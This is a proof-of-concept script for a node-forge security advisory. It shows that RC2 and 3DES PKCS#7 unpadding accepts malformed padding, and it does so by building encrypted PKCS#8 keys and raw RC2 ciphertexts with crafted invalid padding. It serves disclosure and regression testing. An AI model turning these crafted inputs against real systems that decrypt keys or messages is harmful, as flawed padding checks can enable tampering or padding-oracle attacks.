// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-2j99-9xr9-8qvj
//
// BlockCraft (@block-crafts)
//
// Regression tests: tests/unit/rc2.js ("PKCS#7 padding checks").
//
// Run: node tests/pocs/ghsa-2j99-9xr9-8qvj.js

// 1. Through the public PKCS#8 API.

var forge = require('../..');
var asn1 = forge.asn1, pki = forge.pki, util = forge.util;

// Synthetic RSA key, wrapped as PKCS#8 PrivateKeyInfo (DER)
var keys = pki.rsa.generateKeyPair({bits: 512, e: 0x10001});
var der = asn1.toDer(pki.wrapRsaPrivateKey(
  pki.privateKeyToAsn1(keys.privateKey))).getBytes();

// Plaintext with malformed padding: the DER is intact, then zero bytes and
// a final count byte larger than one 8-byte block. PKCS#7 requires n bytes
// of value n with 1 <= n <= 8.
var n = 8 - (der.length % 8);
var pt = der + '\x00'.repeat(n + 7) + String.fromCharCode(n + 8);

function encryptedPkcs8Pem(oidName, password) {
  var salt = forge.random.getBytesSync(8), count = 2048;
  var kdf = function(id, len) {
    return pki.pbe.generatePkcs12Key(password, new util.ByteBuffer(salt), id, count, len);
  };
  var c;
  if(oidName === 'pbewithSHAAnd40BitRC2-CBC') {
    c = forge.rc2.createEncryptionCipher(kdf(1, 5).getBytes(), 40);
    c.start(kdf(2, 8).getBytes());
    c.update(util.createBuffer(pt));
    c.finish(function() { return true; });        // add no padding
  } else {
    c = forge.des.createEncryptionCipher(kdf(1, 24));
    c.mode.pad = function() { return true; };     // add no padding
    c.start(kdf(2, 24));
    c.update(util.createBuffer(pt));
    c.finish();
  }
  var countBytes = util.createBuffer(); countBytes.putInt16(count);
  var U = asn1.Class.UNIVERSAL, T = asn1.Type;
  return pki.encryptedPrivateKeyToPem(asn1.create(U, T.SEQUENCE, true, [
    asn1.create(U, T.SEQUENCE, true, [
      asn1.create(U, T.OID, false, asn1.oidToDer(pki.oids[oidName]).getBytes()),
      asn1.create(U, T.SEQUENCE, true, [
        asn1.create(U, T.OCTETSTRING, false, salt),
        asn1.create(U, T.INTEGER, false, countBytes.getBytes())])]),
    asn1.create(U, T.OCTETSTRING, false, c.output.getBytes())]));
}

['pbewithSHAAnd40BitRC2-CBC', 'pbeWithSHAAnd3-KeyTripleDES-CBC'].forEach(function(oid) {
  var key = pki.decryptRsaPrivateKey(encryptedPkcs8Pem(oid, 'password'), 'password');
  console.log(oid, '->', key ? 'key returned, n matches: ' +
    (key.n.compareTo(keys.privateKey.n) === 0) : 'null (rejected)');
});

// 2. Directly on the RC2 cipher.

var forge = require('../..');

var key = forge.util.hexToBytes('00112233445566778899aabbccddeeff');
var iv = forge.util.hexToBytes('a1a2a3a4a5a6a7a8');

function encryptRaw(bytes) {        // RC2-CBC encrypt, no padding added
  var c = forge.rc2.createEncryptionCipher(key, 128);
  c.start(iv);
  c.update(forge.util.createBuffer(bytes));
  c.finish(function() { return true; });
  return c.output.getBytes();
}
function decrypt(ct) {              // RC2-CBC decrypt, default PKCS#7 unpadding
  var d = forge.rc2.createDecryptionCipher(key, 128);
  d.start(iv);
  d.update(forge.util.createBuffer(ct));
  var ok = d.finish();
  return ok + ' ' + JSON.stringify(d.output.getBytes());
}

var msg = 'ABCDEFGHIJKLMNOP';      // two 8-byte blocks
console.log(decrypt(encryptRaw(msg + '\x08\x08\x08\x08\x08\x08\x08\x08'))); // valid
console.log(decrypt(encryptRaw(msg + '\x01\x02\x03\x04\x05\x06\x07\x00'))); // count 0
console.log(decrypt(encryptRaw(msg + '\x00\x00\x00\x00\x00\x00\x00\x03'))); // mismatched bytes
console.log(decrypt(encryptRaw(msg + '\x10\x10\x10\x10\x10\x10\x10\x10'))); // count 16 > 8
console.log(decrypt(encryptRaw(msg + '\x18\x18\x18\x18\x18\x18\x18\x18'))); // count 24
